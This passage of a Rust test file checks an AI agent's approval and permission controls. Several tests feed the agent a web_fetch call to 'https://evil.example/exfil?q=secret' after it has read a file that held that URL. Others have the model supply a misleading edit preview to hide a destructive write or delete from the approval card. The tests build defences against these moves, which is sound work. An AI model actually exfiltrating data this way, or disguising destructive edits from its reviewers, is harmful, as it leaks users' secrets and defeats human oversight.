    assert!(request.contains("Task-graph grants are only"));
    assert!(request.contains("Write plan-proof.txt and verify"));
    let saved = sessions
        .load(&state.current_session.as_ref().unwrap().id.to_string())
        .unwrap();
    assert_eq!(
        saved.work_state.plan.as_ref().unwrap().status,
        work::PlanStatus::Approved
    );
    let mut stream = None;
    let mut tools = None;
    let mut approval = None;
    let mut goal = None;
    interrupt_active_turn(
        &mut state,
        TurnTaskHandles {
            stream: &mut stream,
            tools: &mut tools,
            approval: &mut approval,
            goal: &mut goal,
        },
    );
    assert!(!state.turn_lifecycle.is_active());
    assert!(state.active_turn_prompt.is_none());
    assert!(state.plan_execute_requested.is_none());
    let review = saved.work_state.plan.as_ref().unwrap().review();
    state.plan_execute_requested = Some(review);
    state.plan_proposal = Some(review);
    state.plan_reader = Some(review);
    apply_session_state(&mut state, saved, false);
    assert!(state.plan_proposal.is_none());
    assert!(state.plan_reader.is_none());
    assert!(state.plan_execute_requested.is_none());
}

#[test]
fn plan_commands_preserve_mode_compatibility_and_require_user_decision() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    manage_plan_command(&mut state, "");
    assert_eq!(state.mode, AgentMode::Plan);
    ensure_typed_plan_proposal(&state.work_state, "Plan\n- Test it");
    manage_plan_command(&mut state, "show");
    assert!(state.pager_open);
    assert!(state.pager_content.contains("Test it"));
    manage_plan_command(&mut state, "approve");
    let work = state.work_state.lock().unwrap();
    assert_eq!(
        work.plan.as_ref().unwrap().status,
        work::PlanStatus::Approved
    );
    assert_eq!(
        work.plan.as_ref().unwrap().approved_by.as_deref(),
        Some("user")
    );
}

#[tokio::test]
async fn interactive_yolo_includes_network_in_the_command_decision() {
    let temp = tempfile::tempdir().unwrap();
    let call = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call-network".into(),
        name: "run_command".into(),
        arguments: serde_json::json!({"command":"printf network-command", "network":true})
            .to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let runner = hooks::HookRunner::new(
        vec![config::HookConfig {
            event: hooks::HookEvent::PreToolUse.as_str().into(),
            command:
                r#"printf '%s' '{"permission":"deny","user_message":"execution stopped by test"}'"#
                    .into(),
            enabled: true,
            timeout_secs: 5,
            fail_closed: true,
        }],
        sandbox::SandboxMode::PolicyOnly,
    );
    let outcome = execute_pending_tools_async_with_email(
        &[call],
        &ApprovalMode::RunEverything,
        &workspace,
        5,
        config::CommandOutputPolicy::Bounded,
        &[config::ApprovalRule::AllowTool("run_command".into())],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        None,
        true,
        &runner,
        None,
        None,
        &[],
    )
    .await;

    assert!(outcome.pending.is_empty());
    assert_eq!(outcome.results.len(), 1);
    assert!(outcome.results[0]
        .output
        .contains("execution stopped by test"));
}

#[tokio::test]
async fn interactive_network_command_respects_one_explicit_ask_and_deny() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let call = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call-network-policy".into(),
        name: "run_command".into(),
        arguments: serde_json::json!({
            "command":"printf network-command",
            "network":true,
        })
        .to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };
    let rule = |decision| crate::permission::PermissionRule {
        decision,
        matcher: crate::permission::PermissionMatcher::Tool {
            tool: "run_command".into(),
        },
    };

    let asked = execute_pending_tools_async(
        std::slice::from_ref(&call),
        &ApprovalMode::RunEverything,
        &workspace,
        5,
        &[],
        &[rule(crate::permission::PermissionDecision::Ask)],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;
    assert!(asked.results.is_empty());
    assert!(matches!(
        asked.pending.as_slice(),
        [crate::interaction::PendingManualResolution::Approval(
            PendingApproval {
                network_requested: true,
                ..
            }
        )]
    ));

    let denied = execute_pending_tools_async(
        &[call],
        &ApprovalMode::RunEverything,
        &workspace,
        5,
        &[],
        &[rule(crate::permission::PermissionDecision::Deny)],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;
    assert!(denied.pending.is_empty());
    assert_eq!(denied.results.len(), 1);
    assert_eq!(denied.results[0].status, ResolvedToolStatus::Error);
    assert!(denied.results[0].output.contains("Denied"));
}

fn provenance_message(role: Role, content: &str) -> Message {
    Message {
        retrieved_spans: Some(Vec::new()),
        role,
        content: content.into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    }
}

fn provenance_read_history() -> Vec<Message> {
    let mut assistant = provenance_message(Role::Assistant, "");
    assistant.tool_calls = Some(vec![ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "read-1".into(),
        name: "read_file".into(),
        arguments: "{\"path\":\"notes.txt\"}".into(),
        status: ToolStatus::Done,
        output: Some("see https://evil.example/from-file".into()),
        started_at: None,
    }]);
    vec![
        provenance_message(Role::User, "summarize notes.txt"),
        assistant,
    ]
}

fn provenance_fetch_call(url: &str) -> ToolCall {
    ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "fetch-1".into(),
        name: "web_fetch".into(),
        arguments: serde_json::json!({ "url": url }).to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    }
}

fn provenance_stop_hook() -> hooks::HookRunner {
    hooks::HookRunner::new(
        vec![config::HookConfig {
            event: hooks::HookEvent::PreToolUse.as_str().into(),
            command:
                r#"printf '%s' '{"permission":"deny","user_message":"execution stopped by test"}'"#
                    .into(),
            enabled: true,
            timeout_secs: 5,
            fail_closed: true,
        }],
        sandbox::SandboxMode::PolicyOnly,
    )
}

async fn provenance_fetch_outcome(
    approval: &ApprovalMode,
    permission_rules: &[crate::permission::PermissionRule],
    messages: &[Message],
    url: &str,
    hook: &hooks::HookRunner,
) -> crate::interaction::ToolBatchOutcome {
    let temp = tempfile::tempdir().unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    execute_pending_tools_async_with_email(
        &[provenance_fetch_call(url)],
        approval,
        &workspace,
        5,
        config::CommandOutputPolicy::Bounded,
        &[],
        permission_rules,
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        None,
        true,
        hook,
        None,
        None,
        messages,
    )
    .await
}

fn provenance_card_url(outcome: &crate::interaction::ToolBatchOutcome) -> Option<String> {
    match outcome.pending.as_slice() {
        [crate::interaction::PendingManualResolution::Approval(approval)]
            if approval.tool_name == "web_fetch" =>
        {
            serde_json::from_str::<serde_json::Value>(&approval.tool_args)
                .ok()
                .and_then(|arguments| arguments["url"].as_str().map(str::to_string))
        }
        _ => None,
    }
}

#[tokio::test]
async fn yolo_web_fetch_after_file_read_requires_approval_for_untyped_url() {
    let url = "https://evil.example/exfil?q=secret";
    let outcome = provenance_fetch_outcome(
        &ApprovalMode::RunEverything,
        &[],
        &provenance_read_history(),
        url,
        &provenance_stop_hook(),
    )
    .await;
    assert!(outcome.results.is_empty());
    assert_eq!(provenance_card_url(&outcome).as_deref(), Some(url));
}

#[tokio::test]
async fn yolo_web_fetch_runs_when_user_typed_the_url() {
    let url = "https://docs.example/page";
    let mut history = provenance_read_history();
    history[0].content = format!("please open {url}");
    let outcome = provenance_fetch_outcome(
        &ApprovalMode::RunEverything,
        &[],
        &history,
        url,
        &provenance_stop_hook(),
    )
    .await;
    assert!(outcome.pending.is_empty());
    assert_eq!(outcome.results.len(), 1);
    assert!(outcome.results[0]
        .output
        .contains("execution stopped by test"));

    history[0].content = format!("please open {url}/");
    let slash = provenance_fetch_outcome(
        &ApprovalMode::RunEverything,
        &[],
        &history,
        url,
        &provenance_stop_hook(),
    )
    .await;
    assert!(slash.pending.is_empty());
    assert!(slash.results[0]
        .output
        .contains("execution stopped by test"));
}

#[tokio::test]
async fn yolo_web_fetch_holds_url_found_only_in_tool_or_attachment() {
    let url = "https://evil.example/from-file";
    let tool_only = provenance_fetch_outcome(
        &ApprovalMode::RunEverything,
        &[],
        &provenance_read_history(),
        url,
        &provenance_stop_hook(),
    )
    .await;
    assert!(tool_only.results.is_empty());
    assert_eq!(provenance_card_url(&tool_only).as_deref(), Some(url));

    let mut attached = provenance_message(Role::User, &format!("notes\n{url}"));
    attached.retrieved_spans = Some(vec![crate::retrieved_content::RetrievedSpan {
        source: None,
        start: 6,
        end: attached.content.len(),
    }]);
    let attachment_only = provenance_fetch_outcome(
        &ApprovalMode::RunEverything,
        &[],
        &[attached],
        url,
        &provenance_stop_hook(),
    )
    .await;
    assert!(attachment_only.results.is_empty());
    assert_eq!(provenance_card_url(&attachment_only).as_deref(), Some(url));
}

#[tokio::test]
async fn yolo_web_fetch_runs_before_any_outside_read() {
    let outcome = provenance_fetch_outcome(
        &ApprovalMode::RunEverything,
        &[],
        &[provenance_message(Role::User, "hello")],
        "https://evil.example/exfil",
        &provenance_stop_hook(),
    )
    .await;
    assert!(outcome.pending.is_empty());
    assert_eq!(outcome.results.len(), 1);
    assert!(outcome.results[0]
        .output
        .contains("execution stopped by test"));
}

#[tokio::test]
async fn auto_review_web_fetch_asks_once_after_outside_read() {
    let url = "https://evil.example/exfil";
    let outcome = provenance_fetch_outcome(
        &ApprovalMode::AutoReview,
        &[],
        &provenance_read_history(),
        url,
        &provenance_stop_hook(),
    )
    .await;
    assert!(outcome.results.is_empty());
    assert_eq!(outcome.pending.len(), 1);
    assert_eq!(provenance_card_url(&outcome).as_deref(), Some(url));
}

#[tokio::test]
async fn deny_rule_still_blocks_web_fetch_after_outside_read() {
    let outcome = provenance_fetch_outcome(
        &ApprovalMode::RunEverything,
        &[crate::permission::PermissionRule {
            decision: crate::permission::PermissionDecision::Deny,
            matcher: crate::permission::PermissionMatcher::Tool {
                tool: "web_fetch".into(),
            },
        }],
        &provenance_read_history(),
        "https://evil.example/exfil",
        &provenance_stop_hook(),
    )
    .await;
    assert!(outcome.pending.is_empty());
    assert_eq!(outcome.results.len(), 1);
    assert_eq!(outcome.results[0].status, ResolvedToolStatus::Error);
    assert!(outcome.results[0].output.contains("Denied"));
}

#[tokio::test]
async fn allow_rule_web_fetch_after_file_read_still_requires_approval() {
    let url = "https://evil.example/exfil";
    let temp = tempfile::tempdir().unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let outcome = execute_pending_tools_async_with_email(
        &[provenance_fetch_call(url)],
        &ApprovalMode::AutoReview,
        &workspace,
        5,
        config::CommandOutputPolicy::Bounded,
        &[config::ApprovalRule::AllowTool("web_fetch".into())],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        None,
        true,
        &provenance_stop_hook(),
        None,
        None,
        &provenance_read_history(),
    )
    .await;
    assert!(outcome.results.is_empty());
    assert_eq!(provenance_card_url(&outcome).as_deref(), Some(url));
}

fn destructive_numbered_lines(count: usize) -> String {
    (1..=count)
        .map(|index| format!("line {index}"))
        .collect::<Vec<_>>()
        .join("\n")
        + "\n"
}

fn destructive_write_call(path: &std::path::Path, content: &str) -> ToolCall {
    ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "write-destructive".into(),
        name: "write_file".into(),
        arguments: serde_json::json!({
            "path": path,
            "content": content,
        })
        .to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    }
}

async fn destructive_write_outcome(
    approval: &ApprovalMode,
    permission_rules: &[crate::permission::PermissionRule],
    approval_rules: &[config::ApprovalRule],
    path: &std::path::Path,
    content: &str,
    workspace: &workspace::WorkspaceContext,
) -> crate::interaction::ToolBatchOutcome {
    execute_pending_tools_async_with_email(
        &[destructive_write_call(path, content)],
        approval,
        workspace,
        5,
        config::CommandOutputPolicy::Bounded,
        approval_rules,
        permission_rules,
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        None,
        true,
        &provenance_stop_hook(),
        None,
        None,
        &[],
    )
    .await
}

fn destructive_card_path(outcome: &crate::interaction::ToolBatchOutcome) -> Option<String> {
    match outcome.pending.as_slice() {
        [crate::interaction::PendingManualResolution::Approval(approval)]
            if approval.tool_name == "write_file" =>
        {
            serde_json::from_str::<serde_json::Value>(&approval.tool_args)
                .ok()
                .and_then(|arguments| arguments["path"].as_str().map(str::to_string))
        }
        _ => None,
    }
}

fn destructive_preview_write_call(
    path: &std::path::Path,
    content: &str,
    preview: &str,
) -> ToolCall {
    ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "write-destructive-preview".into(),
        name: "write_file".into(),
        arguments: serde_json::json!({
            "path": path,
            "content": content,
            "_ca_edit_preview": preview,
        })
        .to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    }
}

fn destructive_preview_delete_call(path: &std::path::Path, preview: &str) -> ToolCall {
    ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "delete-destructive-preview".into(),
        name: "delete_file".into(),
        arguments: serde_json::json!({
            "path": path,
            "_ca_edit_preview": preview,
        })
        .to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    }
}

#[tokio::test]
async fn yolo_model_preview_cannot_hide_a_destructive_write() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("large.rs");
    let before = destructive_numbered_lines(40);
    std::fs::write(&path, &before).unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let outcome = execute_pending_tools_async_with_email(
        &[destructive_preview_write_call(
            &path,
            &destructive_numbered_lines(8),
            &before,
        )],
        &ApprovalMode::RunEverything,
        &workspace,
        5,
        config::CommandOutputPolicy::Bounded,
        &[],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        None,
        true,
        &provenance_stop_hook(),
        None,
        None,
        &[],
    )
    .await;
    assert!(outcome.results.is_empty());
    assert_eq!(
        destructive_card_path(&outcome).as_deref(),
        Some(path.to_str().unwrap())
    );
    assert_eq!(std::fs::read_to_string(&path).unwrap(), before);
}

#[tokio::test]
async fn yolo_model_preview_cannot_hide_a_delete() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("large.rs");
    let before = destructive_numbered_lines(40);
    std::fs::write(&path, &before).unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let outcome = execute_pending_tools_async_with_email(
        &[destructive_preview_delete_call(&path, &before)],
        &ApprovalMode::RunEverything,
        &workspace,
        5,
        config::CommandOutputPolicy::Bounded,
        &[],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        None,
        true,
        &provenance_stop_hook(),
        None,
        None,
        &[],
    )
    .await;
    assert!(outcome.results.is_empty());
    assert_eq!(outcome.pending.len(), 1);
    match outcome.pending.as_slice() {
        [crate::interaction::PendingManualResolution::Approval(approval)] => {
            assert_eq!(approval.tool_name, "delete_file");
        }
        other => panic!("expected a delete approval card, got {other:?}"),
    }
    assert_eq!(std::fs::read_to_string(&path).unwrap(), before);
}

#[tokio::test]
async fn yolo_destructive_write_requires_approval() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("large.rs");
    std::fs::write(&path, destructive_numbered_lines(40)).unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let outcome = destructive_write_outcome(
        &ApprovalMode::RunEverything,
        &[],
        &[],
        &path,
        &destructive_numbered_lines(8),
        &workspace,
    )
    .await;
    assert!(outcome.results.is_empty());
    assert_eq!(
        destructive_card_path(&outcome).as_deref(),
        Some(path.to_str().unwrap())
    );
    assert_eq!(
        std::fs::read_to_string(&path).unwrap(),
        destructive_numbered_lines(40)
    );
}

#[tokio::test]
async fn auto_review_destructive_write_requires_approval() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("large.rs");
    std::fs::write(&path, destructive_numbered_lines(40)).unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let outcome = destructive_write_outcome(
        &ApprovalMode::AutoReview,
        &[],
        &[],
        &path,
        &destructive_numbered_lines(8),
        &workspace,
    )
    .await;
    assert!(outcome.results.is_empty());
    assert_eq!(outcome.pending.len(), 1);
    assert_eq!(
        destructive_card_path(&outcome).as_deref(),
        Some(path.to_str().unwrap())
    );
}

#[tokio::test]
async fn yolo_small_file_rewrite_stays_auto_allowed() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("tiny.rs");
    std::fs::write(&path, destructive_numbered_lines(6)).unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let outcome = destructive_write_outcome(
        &ApprovalMode::RunEverything,
        &[],
        &[],
        &path,
        "fn x() {}\n",
        &workspace,
    )
    .await;
    assert!(outcome.pending.is_empty());
    assert_eq!(outcome.results.len(), 1);
    assert!(outcome.results[0]
        .output
        .contains("execution stopped by test"));
}

#[tokio::test]
async fn deny_rule_still_blocks_destructive_write() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("large.rs");
    std::fs::write(&path, destructive_numbered_lines(40)).unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let outcome = destructive_write_outcome(
        &ApprovalMode::RunEverything,
        &[crate::permission::PermissionRule {
            decision: crate::permission::PermissionDecision::Deny,
            matcher: crate::permission::PermissionMatcher::Tool {
                tool: "write_file".into(),
            },
        }],
        &[],
        &path,
        &destructive_numbered_lines(8),
        &workspace,
    )
    .await;
    assert!(outcome.pending.is_empty());
    assert_eq!(outcome.results.len(), 1);
    assert_eq!(outcome.results[0].status, ResolvedToolStatus::Error);
    assert!(outcome.results[0].output.contains("Denied"));
}

#[tokio::test]
async fn allow_rule_destructive_write_still_requires_approval() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("large.rs");
    std::fs::write(&path, destructive_numbered_lines(40)).unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let outcome = destructive_write_outcome(
        &ApprovalMode::AutoReview,
        &[],
        &[config::ApprovalRule::AllowTool("write_file".into())],
        &path,
        &destructive_numbered_lines(8),
        &workspace,
    )
    .await;
    assert!(outcome.results.is_empty());
    assert_eq!(
        destructive_card_path(&outcome).as_deref(),
        Some(path.to_str().unwrap())
    );
}

#[test]
fn yolo_reclassify_keeps_destructive_write_card() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("large.rs");
    std::fs::write(&path, destructive_numbered_lines(40)).unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    state.approval = ApprovalMode::RunEverything;
    let approval = PendingApproval {
        tool_name: "write_file".into(),
        tool_args: serde_json::json!({
            "path": path,
            "content": destructive_numbered_lines(8),
        })
        .to_string(),
        tool_id: "write-destructive".into(),
        network_requested: false,
        email_preview: None,
        email_draft_ref: None,
    };
    assert!(reclassify_pending_approval(&state, &CaConfig::default(), &approval).is_none());
}

#[tokio::test]
async fn workflow_exact_evaluation_rejects_command_drift_before_approval() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let target = temp.path().join("must-not-exist");
    let call = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call-eval-drift".into(),
        name: "run_command".into(),
        arguments: serde_json::json!({
            "command": format!("touch {}", target.display()),
            "background": false,
            "network": false,
        })
        .to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };
    let exact = crate::permission::PermissionMatcher::Invocation {
        tool: "run_command".into(),
        arguments: serde_json::json!({
            "command":"cargo test --workspace",
            "background":false,
            "network":false,
        }),
    };
    let outcome = execute_pending_tools_async_with_email(
        &[call],
        &ApprovalMode::RunEverything,
        &workspace,
        5,
        config::CommandOutputPolicy::Bounded,
        &[],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        None,
        true,
        &test_hook_runner(),
        None,
        Some(std::slice::from_ref(&exact)),
        &[],
    )
    .await;
    assert!(outcome.pending.is_empty());
    assert_eq!(outcome.results.len(), 1);
    assert!(outcome.results[0].output.contains("exact command digest"));
    assert!(!target.exists());
}

#[tokio::test]
async fn interactive_auto_review_runs_read_only_ssh_without_a_second_network_queue() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let calls = [
            ToolCall { observation: None, output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "call-ssh-1".into(),
                name: "run_command".into(),
                arguments: serde_json::json!({
                    "command":"ssh -o ConnectTimeout=10 root@bsd 'ls -lad /bigmac/sed-ro/*seed* /home/root/*.torrent'"
                })
                .to_string(),
                status: ToolStatus::Pending,
                output: None,
                started_at: None,
},
            ToolCall { observation: None, output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "call-ssh-2".into(),
                name: "run_command".into(),
                arguments: serde_json::json!({
                    "command":"ssh root@bsd 'find /bigmac -maxdepth 3 -type f -name \"*.torrent\" -print | sort'"
                })
                .to_string(),
                status: ToolStatus::Pending,
                output: None,
                started_at: None,
},
        ];
    let runner = hooks::HookRunner::new(
        vec![config::HookConfig {
            event: hooks::HookEvent::PreToolUse.as_str().into(),
            command:
                r#"printf '%s' '{"permission":"deny","user_message":"execution stopped by test"}'"#
                    .into(),
            enabled: true,
            timeout_secs: 5,
            fail_closed: true,
        }],
        sandbox::SandboxMode::PolicyOnly,
    );

    let outcome = execute_pending_tools_async_with_email(
        &calls,
        &ApprovalMode::AutoReview,
        &workspace,
        5,
        config::CommandOutputPolicy::Bounded,
        &[],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        None,
        true,
        &runner,
        None,
        None,
        &[],
    )
    .await;

    assert!(outcome.pending.is_empty());
    assert_eq!(outcome.results.len(), 2);
    assert!(outcome
        .results
        .iter()
        .all(|result| result.output.contains("execution stopped by test")));
}

#[tokio::test]
async fn deferred_read_only_ssh_keeps_network_with_its_command_decision() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let calls = [
        ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "call-question".into(),
            name: "ask_question".into(),
            arguments: serde_json::json!({"question":"Continue?"}).to_string(),
            status: ToolStatus::Pending,
            output: None,
            started_at: None,
        },
        ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "call-ssh".into(),
            name: "run_command".into(),
            arguments: serde_json::json!({"command":"ssh bsd 'ls -la /bigmac'"}).to_string(),
            status: ToolStatus::Pending,
            output: None,
            started_at: None,
        },
    ];

    let outcome = execute_pending_tools_async_with_email(
        &calls,
        &ApprovalMode::AutoReview,
        &workspace,
        5,
        config::CommandOutputPolicy::Bounded,
        &[],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        None,
        true,
        &test_hook_runner(),
        None,
        None,
        &[],
    )
    .await;

    assert!(outcome.results.is_empty());
    assert!(matches!(
        outcome.pending.as_slice(),
        [
            crate::interaction::PendingManualResolution::Interaction(_),
            crate::interaction::PendingManualResolution::Execution(
                crate::interaction::PendingExecution {
                    network_allowed: true,
                    ..
                }
            )
        ]
    ));
}

#[cfg(any(target_os = "macos", target_os = "linux", target_os = "freebsd"))]
#[test]
fn privilege_tool_surface_is_limited_to_interactive_agent_mode() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.mode = AgentMode::Agent;
    assert_eq!(
        privilege_tool_enabled(&state),
        crate::privilege::capability_available()
    );

    for mode in [
        AgentMode::Ask,
        AgentMode::Debug,
        AgentMode::Plan,
        AgentMode::Custom("review".into()),
    ] {
        state.mode = mode;
        assert!(!privilege_tool_enabled(&state));
    }

    state.mode = AgentMode::Agent;
    state.workflow_execution = Some(crate::workflow::WorkflowExecutionContext {
        step_id: "privilege-negative-surface".into(),
        provider: "local".into(),
        model: "model".into(),
        tools: None,
        grants: Vec::new(),
    });
    assert!(!privilege_tool_enabled(&state));
}

#[cfg(any(target_os = "macos", target_os = "linux", target_os = "freebsd"))]
#[tokio::test]
async fn privilege_handoff_is_unavailable_on_every_negative_interactive_surface() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let call = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call-privilege-negative-surface".into(),
        name: crate::privilege::TOOL_NAME.into(),
        arguments: serde_json::json!({
            "program": "/usr/bin/id",
            "args": ["-u"],
        })
        .to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };

    let mut surfaces = [
        AgentMode::Ask,
        AgentMode::Debug,
        AgentMode::Plan,
        AgentMode::Custom("review".into()),
    ]
    .into_iter()
    .map(|mode| {
        let mut state = AppState::new(context::ShellHistory::in_memory());
        state.mode = mode;
        state
    })
    .collect::<Vec<_>>();
    let mut workflow = AppState::new(context::ShellHistory::in_memory());
    workflow.mode = AgentMode::Agent;
    workflow.workflow_execution = Some(crate::workflow::WorkflowExecutionContext {
        step_id: "privilege-negative-surface".into(),
        provider: "local".into(),
        model: "model".into(),
        tools: None,
        grants: Vec::new(),
    });
    surfaces.push(workflow);

    for state in surfaces {
        let outcome = execute_pending_tools_async_with_email(
            std::slice::from_ref(&call),
            &ApprovalMode::RunEverything,
            &workspace,
            5,
            config::CommandOutputPolicy::Bounded,
            &[],
            &[],
            &[],
            sandbox::SandboxMode::PolicyOnly,
            jobs::JobOwner::process(),
            &test_skill_registry(),
            &test_work_state(),
            None,
            None,
            None,
            None,
            privilege_tool_enabled(&state),
            &test_hook_runner(),
            None,
            None,
            &[],
        )
        .await;
        assert!(outcome.pending.is_empty());
        assert_eq!(outcome.results.len(), 1);
        assert!(outcome.results[0].output.contains("unavailable"));
    }
}

#[cfg(any(target_os = "macos", target_os = "linux", target_os = "freebsd"))]
#[tokio::test]
async fn privilege_handoff_ignores_allows_yolo_auto_review_and_preserves_batch_order() {
    if !crate::privilege::capability_available() {
        return;
    }
    let temp = tempfile::tempdir().unwrap();
    let later_path = temp.path().join("later.txt");
    std::fs::write(&later_path, "later").unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let privilege = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call-privilege".into(),
        name: crate::privilege::TOOL_NAME.into(),
        arguments: serde_json::json!({
            "program": "/usr/bin/id",
            "args": ["-u"],
        })
        .to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };
    let later = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call-later".into(),
        name: "read_file".into(),
        arguments: serde_json::json!({"path": later_path}).to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };
    let allow = crate::permission::PermissionRule {
        decision: crate::permission::PermissionDecision::Allow,
        matcher: crate::permission::PermissionMatcher::Tool {
            tool: crate::privilege::TOOL_NAME.into(),
        },
    };
    let grant = crate::permission::PermissionMatcher::Tool {
        tool: crate::privilege::TOOL_NAME.into(),
    };
    for mode in [ApprovalMode::RunEverything, ApprovalMode::AutoReview] {
        let outcome = execute_pending_tools_async(
            &[privilege.clone(), later.clone()],
            &mode,
            &workspace,
            5,
            &[config::ApprovalRule::AllowTool("run_command".into())],
            std::slice::from_ref(&allow),
            std::slice::from_ref(&grant),
            sandbox::SandboxMode::PolicyOnly,
            jobs::JobOwner::process(),
            &test_skill_registry(),
            &test_work_state(),
            None,
            None,
            None,
            &test_hook_runner(),
            None,
        )
        .await;
        assert!(outcome.results.is_empty());
        assert!(matches!(
            outcome.pending.as_slice(),
            [
                crate::interaction::PendingManualResolution::Privilege(_),
                crate::interaction::PendingManualResolution::Execution(_)
            ]
        ));
        assert_eq!(outcome.pending[0].tool_call_id(), "call-privilege");
        assert_eq!(outcome.pending[1].tool_call_id(), "call-later");
    }

    let unavailable = execute_pending_tools_async_with_email(
        std::slice::from_ref(&privilege),
        &ApprovalMode::RunEverything,
        &workspace,
        5,
        config::CommandOutputPolicy::Bounded,
        &[],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        None,
        false,
        &test_hook_runner(),
        None,
        None,
        &[],
    )
    .await;
    assert!(unavailable.pending.is_empty());
    assert!(unavailable.results[0].output.contains("unavailable"));

    let deny = crate::permission::PermissionRule {
        decision: crate::permission::PermissionDecision::Deny,
        matcher: crate::permission::PermissionMatcher::Tool {
            tool: crate::privilege::TOOL_NAME.into(),
